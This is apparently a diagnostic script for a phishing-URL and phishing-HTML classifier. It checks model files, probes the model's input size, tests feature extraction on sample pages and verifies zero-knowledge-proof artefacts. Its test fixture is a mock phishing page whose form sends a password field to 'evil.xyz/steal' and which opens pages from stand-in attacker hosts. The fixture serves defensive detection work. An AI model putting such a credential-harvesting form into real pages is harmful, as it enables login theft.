"""
Full system diagnostic - checks model, features, ZKP status
"""
import joblib, os, numpy as np
from features import extract_url_features, extract_website_features

print("=" * 60)
print("SYSTEM DIAGNOSTIC")
print("=" * 60)

# 1. Check models
print("\n[1] PKL Models in directory:")
for f in os.listdir('.'):
    if f.endswith('.pkl'):
        size_mb = os.path.getsize(f) / 1024 / 1024
        print(f"    {f}: {size_mb:.1f} MB")

# 2. Load model and check its feature count
print("\n[2] Loading best_model_dataset2.pkl ...")
model = joblib.load('best_model_dataset2.pkl')
print(f"    Type: {type(model).__name__}")
try:
    print(f"    n_features_in_: {model.n_features_in_}")
except:
    print("    n_features_in_: unknown")

# 3. Test with various feature dims
for dim in [87, 111, 3000]:
    try:
        dummy = np.random.randn(1, dim).astype(np.float32)
        pred = model.predict(dummy)
        proba = model.predict_proba(dummy)
        print(f"\n    [OK] dim={dim}: pred={pred}, proba={proba}")
    except Exception as e:
        print(f"\n    [FAIL] dim={dim}: {e}")

# 4. Test with phishing HTML features
print("\n[3] Testing HTML features on model...")
phish_html = """<html><body>
<form action="http://evil.xyz/steal">
<input type="password" name="pass">
<input type="text" name="user">
</form>
<script>window.open('http://evil.com')</script>
<iframe src="http://steal.xyz"></iframe>
</body></html>"""

safe_html = "<html><body><h1>Welcome</h1><p>Safe content</p></body></html>"

pf = extract_website_features(phish_html).reshape(1, -1)
sf = extract_website_features(safe_html).reshape(1, -1)
print(f"    Phishing HTML features shape: {pf.shape}")
try:
    pp = model.predict(pf)
    pproba = model.predict_proba(pf)
    print(f"    Phishing HTML pred: {pp}, proba: {pproba}")
    sp = model.predict(sf)
    sproba = model.predict_proba(sf)
    print(f"    Safe HTML pred:     {sp}, proba: {sproba}")
except Exception as e:
    print(f"    HTML prediction error: {e}")

# 5. Check ZKP artifacts
print("\n[4] ZKP Artifacts:")
zkp_dir = "zkp_artefacts"
if os.path.exists(zkp_dir):
    for model_name in os.listdir(zkp_dir):
        model_path = os.path.join(zkp_dir, model_name)
        if os.path.isdir(model_path):
            files = os.listdir(model_path)
            has_pk = "pk.key" in files
            has_vk = "vk.key" in files
            has_compiled = "compiled.ezkl" in files
            status = "READY" if (has_pk and has_vk and has_compiled) else "INCOMPLETE"
            print(f"    {model_name}: {status} (files: {files})")
else:
    print("    No zkp_artefacts directory found - run SRS & Setup first")

print("\n" + "=" * 60)
print("DIAGNOSTIC COMPLETE")
print("=" * 60)
